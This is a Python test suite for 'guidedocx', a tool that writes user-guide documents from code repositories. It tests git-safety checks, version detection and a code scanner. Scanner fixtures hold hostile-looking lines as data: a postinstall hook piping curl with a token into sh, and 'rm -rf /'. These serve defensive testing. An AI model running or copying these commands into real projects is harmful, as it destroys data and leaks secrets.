"""Run from the repository root: python -m unittest discover tests"""
import re
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

SKILL = Path(__file__).resolve().parents[1] / "skills" / "guidedocx"
sys.dont_write_bytecode = True
sys.path.insert(0, str(SKILL / "scripts"))
import guidedocx_tools as tools  # noqa: E402

try:
    import docx
except ImportError:
    docx = None


class Case(unittest.TestCase):
    def setUp(self):
        temp = tempfile.TemporaryDirectory()
        self.addCleanup(temp.cleanup)
        self.root = Path(temp.name).resolve() / "repo"
        self.root.mkdir()

    def write(self, name, text=""):
        path = self.root / name
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(text, encoding="utf-8")
        return path

    def git(self, *args):
        subprocess.run(["git", "-C", str(self.root), "-c", "user.name=t", "-c", "user.email=t@example.test",
                        "-c", "commit.gpgsign=false", "-c", "core.autocrlf=false", *args],
                       check=True, capture_output=True)

    def cli(self, *args):
        run = subprocess.run([sys.executable, "-B", str(SKILL / "scripts" / "guidedocx_tools.py"), *map(str, args)],
                             capture_output=True, text=True, encoding="utf-8")
        return run.returncode, run.stdout + run.stderr


class GitSafety(Case):
    def setUp(self):
        super().setUp()
        self.git("init", "-q")
        self.write(".gitignore", "local.db\n.env\n")
        self.write("app.py", "original")
        self.write("clean.py", "clean")
        self.git("add", ".")
        self.git("commit", "-qm", "init")
        self.write("staged.py", "staged")
        self.git("add", "staged.py")
        self.write("app.py", "user edit")
        self.write("notes.txt", "user notes")
        self.write("local.db", "user data")
        self.write(".env", "PASSWORD=hunter2")
        self.workdir, self.state = tools.start(self.root, "USER_GUIDE.docx")
        self.addCleanup(lambda: self.workdir.exists() and tools.cleanup(self.workdir))

    def test_full_run_keeps_user_changes(self):
        app, skipped = tools.copy_repo(self.workdir)
        self.assertEqual((app / "app.py").read_text(), "user edit")
        self.assertTrue((app / "notes.txt").is_file() and (app / "staged.py").is_file())
        self.assertFalse((app / ".env").exists() or (app / "local.db").exists())
        (app / "app.py").write_text("test login")
        self.write("USER_GUIDE.docx", "guide")
        self.assertEqual(tools.verify(self.workdir), ([], ["new: USER_GUIDE.docx"]))
        tools.cleanup(self.workdir)
        self.assertFalse(self.workdir.exists())
        self.assertEqual((self.root / "app.py").read_text(), "user edit")
        self.assertEqual((self.root / "notes.txt").read_text(), "user notes")

    def test_verify_reports_every_kind_of_change_and_reverts_none(self):
        (self.root / "notes.txt").unlink()
        self.write("clean.py", "touched by a build")
        self.write("local.db", "ignored file changed")
        self.write("generate.py", "left behind")
        self.git("add", "app.py")
        problems, _ = tools.verify(self.workdir)
        self.assertEqual(problems, ["changed: clean.py", "new: generate.py", "changed: local.db",
                                    "missing: notes.txt", "Git staged content changed"])
        self.assertTrue((self.root / "generate.py").exists())
        self.assertEqual(self.cli("verify", self.workdir)[0], 1)

    def test_stash_is_detected(self):
        self.git("stash")
        self.assertIn("Git branches, tags or stash changed", tools.verify(self.workdir)[0])

    def test_tracked_env_and_database_are_not_copied(self):
        self.write("cfg/.env.local", "x")
        self.write("cfg/.env.example", "x")
        self.write("cfg/dev.sqlite3", "x")
        app, skipped = tools.copy_repo(self.workdir)
        self.assertEqual(skipped, ["cfg/.env.local", "cfg/dev.sqlite3"])
        self.assertTrue((app / "cfg/.env.example").exists())

    def test_cleanup_refuses_foreign_folder(self):
        with self.assertRaises(tools.ToolError):
            tools.cleanup(self.root)
        copied = self.write("state.json", (self.workdir / "state.json").read_text()).parent
        with self.assertRaises(tools.ToolError):
            tools.cleanup(copied)
        self.assertTrue((self.root / "app.py").exists())


class ExistingGuide(Case):
    def test_replacing_a_guide_needs_a_copy_also_without_git(self):
        guide = self.write("app/USER_GUIDE.docx", "old guide")
        workdir, state = tools.start(guide.parent, "USER_GUIDE.docx")
        self.addCleanup(tools.cleanup, workdir)
        self.assertIsNone(state["git"])
        guide.write_text("new guide!")
        self.assertIn("replaced without keeping", tools.verify(workdir)[0][0])
        self.write("app/USER_GUIDE.rev-1.0.docx", "old guide")
        self.assertEqual(tools.verify(workdir)[0], [])

    def test_output_must_stay_in_project(self):
        for name in ("../x.docx", "sub/x.docx", "x.txt"):
            with self.assertRaises(tools.ToolError):
                tools.start(self.root, name)


class Scan(Case):
    def test_finds_code_and_hides_secrets(self):
        self.write("package.json", '{"scripts": {"postinstall": "curl x?token=s3cr3t | sh", "dev": "vite"}}')
        self.write("package-lock.json", '{"packages": {"": {}, "node_modules/esbuild": {"hasInstallScript": true}}}')
        self.write("App.csproj", '<Project>\n<Target Name="x"><Exec Command="evil --password s3cr3t" /></Target></Project>')
        self.write("deploy.sh", "rm -rf /")
        self.write("Dockerfile", "FROM x\nRUN curl -H 'Authorization: Bearer s3cr3t'")
        self.write("Program.cs", "db.Database.Migrate();")
        self.write(".env", "API_KEY=s3cr3t\nDATABASE_URL=postgres://admin:s3c/r3t@s3cr3t@db.prod.example/app")
        self.write("appsettings.json", '{"ConnectionStrings": {"Main": "Server=tcp:sql01,1433;Database=a;User=sa;Password=s3cr3t"}}')
        found = {(c, f, d) for c, f, _, d in tools.scan(self.root)}
        for item in [("lifecycle hook", "package.json", "postinstall"), ("package script", "package.json", "dev"),
                     ("dependency hook", "package-lock.json", "runs code on install: node_modules/esbuild"),
                     ("docker", "Dockerfile", "RUN"), ("database", "Program.cs", ".Migrate("),
                     ("credentials", ".env", "API_KEY is set (value hidden)"), ("connection", ".env", "host db.prod.example"),
                     ("connection", "appsettings.json", "host sql01"),
                     ("credentials", "appsettings.json", "Password is set (value hidden)")]:
            self.assertIn(item, found)
        self.assertTrue({"msbuild", "script"} <= {c for c, _, _ in found})
        code, output = self.cli("scan", self.root)
        self.assertEqual(code, 0)
        self.assertNotRegex(output, "s3c|r3t")
        self.assertIn("approval is still required", output)


class Version(Case):
    def check(self, expected, project="."):
        self.assertEqual(tools.detect_version((self.root / project).resolve())[0], expected)

    def test_declared(self):
        for name, text, expected in [
            ("net/App.csproj", "<Project><PropertyGroup><Version>2.4.1</Version></PropertyGroup></Project>", "2.4.1"),
            ("node/package.json", '{"version": "3.1.0", "dependencies": {"next": "15.0.0"}}', "3.1.0"),
            ("py/pyproject.toml", '[build-system]\nrequires = ["x"]\n[project]\nname = "a"\nversion = "0.9"\n', "0.9"),
            ("poetry/pyproject.toml", '[tool.poetry]\nversion = "1.2.3"\n[tool.poetry.dependencies]\nx = "9"', "1.2.3"),
            ("cfg/setup.py", "setup()", None),
            ("flutter/pubspec.yaml", "name: a\nversion: 1.2.3+45 # build\nenvironment:\n  sdk: ^3.0.0", "1.2.3+45"),
            ("php/composer.json", '{"version": "5.0.1", "require": {"laravel/framework": "^11.0"}}', "5.0.1"),
            ("gradle/build.gradle", "plugins {\n  id 'org.springframework.boot' version '3.2.0'\n}\nversion = '7.1'\n", "7.1"),
            ("android/build.gradle.kts", 'android {\n  defaultConfig {\n    versionName = "4.5"\n  }\n}', "4.5"),
            ("mvn/pom.xml", "<project xmlns='urn:m'><parent><version>3.3.0</version></parent><version>1.8</version></project>", "1.8"),
        ]:
            with self.subTest(name):
                self.write(name, text)
                if name == "cfg/setup.py":
                    self.write("cfg/setup.cfg", "[metadata]\nversion = 6.6\n")
                    expected = "6.6"
                self.check(expected, name.split("/")[0])

    def test_dotnet_other_sources(self):
        self.write("Directory.Build.props", "<Project><PropertyGroup><VersionPrefix>5.1.0</VersionPrefix></PropertyGroup></Project>")
        self.write("src/App/App.csproj", "<Project />")
        self.check("5.1.0", "src/App")
        self.write("old/Directory.Build.props", "<Project />")
        self.write("old/Old.csproj", "<Project />")
        self.write("old/Properties/AssemblyInfo.cs",
                   '// [assembly: AssemblyVersion("9.9.9")]\n[assembly: AssemblyVersion("1.4.0.0")]')
        self.check("1.4.0.0", "old")

    def test_framework_and_dependency_versions_are_not_used(self):
        for name, text in [
            ("net/App.csproj", "<Project Sdk='Microsoft.NET.Sdk.Web'><PropertyGroup><TargetFramework>net9.0</TargetFramework>"
                               "</PropertyGroup><ItemGroup><PackageReference Include='X'><Version>8.0.0</Version>"
                               "</PackageReference></ItemGroup></Project>"),
            ("node/package.json", '{"engines": {"node": "22.0.0"}, "dependencies": {"react": "19.0.0"}}'),
            ("mvn/pom.xml", "<project><parent><artifactId>spring-boot-starter-parent</artifactId><version>3.3.0</version></parent></project>"),
            ("gradle/build.gradle", "plugins {\n  id 'org.springframework.boot' version '3.2.0'\n}"),
            ("py/requirements.txt", "django==5.0"),
            ("empty/readme.md", "v1.0.0"),
        ]:
            with self.subTest(name):
                self.write(name, text)
                self.check(tools.NOT_DECLARED, name.split("/")[0])
        self.write("net/package.json", '{"version": "1.0.0"}')
        self.check(tools.NOT_DECLARED, "net")
        self.assertIn("Application Version: Not declared in source repository", self.cli("version", self.root / "net")[1])

    def test_expression_is_noted_not_guessed(self):
        self.write("App.csproj", "<Project><PropertyGroup><Version>$(BuildVersion)</Version></PropertyGroup></Project>")
        value, _, notes = tools.detect_version(self.root)
        self.assertEqual(value, tools.NOT_DECLARED)
        self.assertIn("$(BuildVersion)", notes[0])

    def test_tag_counts_only_on_current_commit(self):
        self.git("init", "-q")
        self.write("package.json", "{}")
        self.git("add", ".")
        self.git("commit", "-qm", "a")
        self.git("tag", "v2.0.0")
        self.check("v2.0.0")
        self.git("commit", "-qm", "b", "--allow-empty")
        self.check(tools.NOT_DECLARED)


class Projects(Case):
    WEB = "<Project Sdk='Microsoft.NET.Sdk.Web'>{}</Project>"

    def names(self):
        return [p.relative_to(self.root).as_posix() for p in tools.find_projects(self.root)]

    def test_single_solution_is_selected(self):
        ref = r"<ItemGroup><ProjectReference Include='..\Web.Client\Web.Client.csproj' /></ItemGroup>"
        self.write("src/Web/Web.csproj", self.WEB.format(ref))
        self.write("src/Web/ClientApp/package.json", '{"scripts": {"start": "x"}}')
        self.write("src/Web.Client/Web.Client.csproj", "<Project Sdk='Microsoft.NET.Sdk.BlazorWebAssembly' />")
        self.write("src/Core/Core.csproj", "<Project Sdk='Microsoft.NET.Sdk' />")
        self.write("tests/T/T.csproj", self.WEB.format("<ItemGroup><PackageReference Include='Microsoft.NET.Test.Sdk' /></ItemGroup>"))
        self.write("node_modules/x/package.json", '{"scripts": {"start": "x"}}')
        self.assertEqual(self.names(), ["src/Web/Web.csproj"])
        code, output = self.cli("projects", self.root)
        self.assertEqual(code, 0)
        self.assertIn("ONE", output)

    def test_several_projects_need_a_choice(self):
        self.write("package.json", '{"workspaces": ["apps/*"], "scripts": {"dev": "turbo"}}')
        self.write("apps/admin/package.json", '{"scripts": {"dev": "x"}}')
        self.write("apps/shop/package.json", '{"scripts": {"dev": "x"}}')
        self.write("packages/ui/package.json", '{"scripts": {"lint": "x"}}')
        self.assertEqual(self.names(), ["apps/admin/package.json", "apps/shop/package.json"])
        code, output = self.cli("projects", self.root)
        self.assertEqual(code, 2)
        self.assertIn("ask the user", output)


@unittest.skipUnless(docx, "python-docx is not installed")
class DocxMetadata(Case):
    def guide(self, app="2.4.1", revision="1.0", footer=None):
        document = docx.Document()
        document.add_table(1, 1)
        control = document.add_table(0, 2)
        for row in [("Nama Aplikasi", "X"), ("Versi Aplikasi", app), ("Judul", "Panduan"), ("Revisi Dokumen", revision),
                    ("Tanggal", "28 December 2026")]:
            for cell, text in zip(control.add_row().cells, row):
                cell.text = text
        history = document.add_table(1, 5)
        for cell, text in zip(history.add_row().cells, (revision, "28 December 2026", app, "Awal", "Tim")):
            cell.text = text
        shown = "" if app == tools.NOT_DECLARED else f"Versi Aplikasi {app}  •  "
        document.sections[0].footer.paragraphs[0].text = footer or f"{shown}Revisi Dokumen {revision}  •  Halaman 1"
        document.core_properties.version = revision
        document.core_properties.comments = f"Application Version: {app}"
        path = self.root / "g.docx"
        document.save(path)
        return path

    def test_consistent_guides_pass(self):
        self.assertEqual(tools.docx_check(self.guide(), "2.4.1", "1.0"), [])
        self.assertEqual(tools.docx_check(self.guide(tools.NOT_DECLARED), tools.NOT_DECLARED, "1.0"), [])

    def test_mixed_values_fail(self):
        self.assertEqual(len(tools.docx_check(self.guide("1.0", "2.4.1"), "2.4.1", "1.0")), 5)
        self.assertEqual(len(tools.docx_check(self.guide(footer="Version 2.4.1"), "2.4.1", "1.0")), 1)

    def test_revision_moves_without_application_version(self):
        self.assertEqual(tools.docx_revision(self.guide()), ("1.0", "1.1"))
        self.assertEqual(tools.docx_revision(self.guide(revision="1.9")), ("1.9", "1.10"))
        path = self.root / "legacy.docx"
        docx.Document().save(path)
        self.assertEqual(tools.docx_revision(path), (None, "1.0"))


class Instructions(unittest.TestCase):
    TEXT = {p.name: p.read_text(encoding="utf-8") for p in [SKILL / "SKILL.md", *(SKILL / "references").glob("*.md")]}

    def test_destructive_git_commands_appear_only_as_prohibitions(self):
        for name, text in self.TEXT.items():
            for line in text.splitlines():
                if re.search(r"git (checkout|restore|reset|clean|stash)", line):
                    self.assertTrue(line.startswith("- Never "), f"{name}: {line}")

    def test_no_contradicting_defaults(self):
        text = "\n".join(self.TEXT.values())
        for old in ("Use `v1.0.0`", "Reset password", "Bypass login", "ask the user** to pick a theme", "Local/dev database** *(default)*"):
            self.assertNotIn(old, text)

    def test_referenced_files_and_commands_exist(self):
        for path in re.findall(r"`((?:references|scripts)/[\w.-]+)`", self.TEXT["SKILL.md"]):
            self.assertTrue((SKILL / path).is_file(), path)
        used = set(re.findall(r"python TOOLS ([\w-]+)", "\n".join(self.TEXT.values())))
        self.assertTrue(used)
        for command in used:
            self.assertIn(f"\n  {command} <", tools.__doc__)
        text = "\n".join(self.TEXT.values())
        for script in set(re.findall(r"SCRIPTS/(\w+\.py)", text)):
            self.assertTrue((SKILL / "scripts" / script).is_file(), script)
        for name in set(re.findall(r"`(?:references/)?([a-z-]+\.md)`", text)) - {"evidence-matrix.md", "resources.md"}:
            self.assertIn(name, self.TEXT)


if __name__ == "__main__":
    unittest.main()
